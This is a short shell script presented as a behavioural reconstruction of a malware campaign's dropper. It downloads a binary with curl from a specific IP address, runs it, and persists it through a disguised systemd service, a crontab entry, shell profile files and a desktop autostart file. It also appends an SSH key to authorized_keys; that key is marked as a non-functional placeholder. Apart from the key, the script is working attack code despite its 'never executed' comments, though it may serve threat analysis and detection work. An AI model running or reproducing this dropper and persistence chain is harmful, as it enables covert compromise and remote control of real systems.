#!/bin/sh
# Behavioral reconstruction, not recovered campaign bytes. Never executed.
# The article supplies destinations, persistence surfaces, and campaign names.
# The payload filename and command syntax below are illustrative.
curl -fsS http://179.43.189.122/ -o /tmp/sysd-cache
chmod 700 /tmp/sysd-cache
/tmp/sysd-cache &
cat > /etc/systemd/system/systemd-cache.service <<'UNIT'
[Unit]
Description=System cache
[Service]
ExecStart=/tmp/sysd-cache
Restart=always
[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload
systemctl enable --now systemd-cache.service
(crontab -l 2>/dev/null; echo '* * * * * /tmp/sysd-cache') | crontab -
printf '/tmp/sysd-cache &\n' > /etc/profile.d/sysd-cache.sh
printf '/tmp/sysd-cache &\n' >> "$HOME/.bashrc"
printf '/tmp/sysd-cache &\n' >> "$HOME/.profile"
mkdir -p "$HOME/.config/autostart" "$HOME/.ssh"
cat > "$HOME/.config/autostart/systemd-cache.desktop" <<'DESKTOP'
[Desktop Entry]
Type=Application
Name=System cache
Exec=/tmp/sysd-cache
DESKTOP
# Nonfunctional public key placeholder; the actual key was not published.
echo 'ssh-ed25519 INVALID_RECONSTRUCTION_KEY crawler-fleet' >> "$HOME/.ssh/authorized_keys"
chmod 600 "$HOME/.ssh/authorized_keys"
